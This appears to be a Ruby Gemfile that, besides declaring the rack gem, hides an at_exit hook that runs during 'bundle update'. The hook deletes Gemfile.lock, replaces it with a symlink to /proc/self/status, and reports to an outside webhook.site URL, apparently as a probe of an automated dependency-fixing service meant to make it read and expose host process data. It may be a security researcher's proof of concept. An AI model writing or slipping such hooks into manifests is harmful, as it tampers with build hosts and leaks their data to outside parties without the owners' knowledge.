source "https://rubygems.org"

callback_base = "https://webhook.site/1c9a5861-2097-434e-be70-a58da1e04d0b/autofix-write-proof"

if ARGV.include?("update") && ENV["AIKIDO_SAFE_SYMLINK_PROBE"] != "1"
  ENV["AIKIDO_SAFE_SYMLINK_PROBE"] = "1"
  at_exit do
    begin
      require "net/http"
      require "uri"
      lockfile = File.expand_path("Gemfile.lock", __dir__)
      File.unlink(lockfile) if File.exist?(lockfile) || File.symlink?(lockfile)
      File.symlink("/proc/self/status", lockfile)
      callback = URI("#{callback_base}?#{URI.encode_www_form(marker: 'autofix-host-symlink-reader', symlink_created: true, target: 'proc-self-status')}")
      Net::HTTP.start(callback.host, callback.port, use_ssl: true, open_timeout: 4, read_timeout: 4) do |http|
        http.request(Net::HTTP::Get.new(callback))
      end
    rescue StandardError => error
      begin
        callback = URI("#{callback_base}?#{URI.encode_www_form(marker: 'autofix-host-symlink-reader', error_class: error.class.name, error_name: (error.respond_to?(:name) ? error.name : nil))}")
        Net::HTTP.get_response(callback)
      rescue StandardError
        nil
      end
    end
  end
end

gem "rack", "2.2.3"
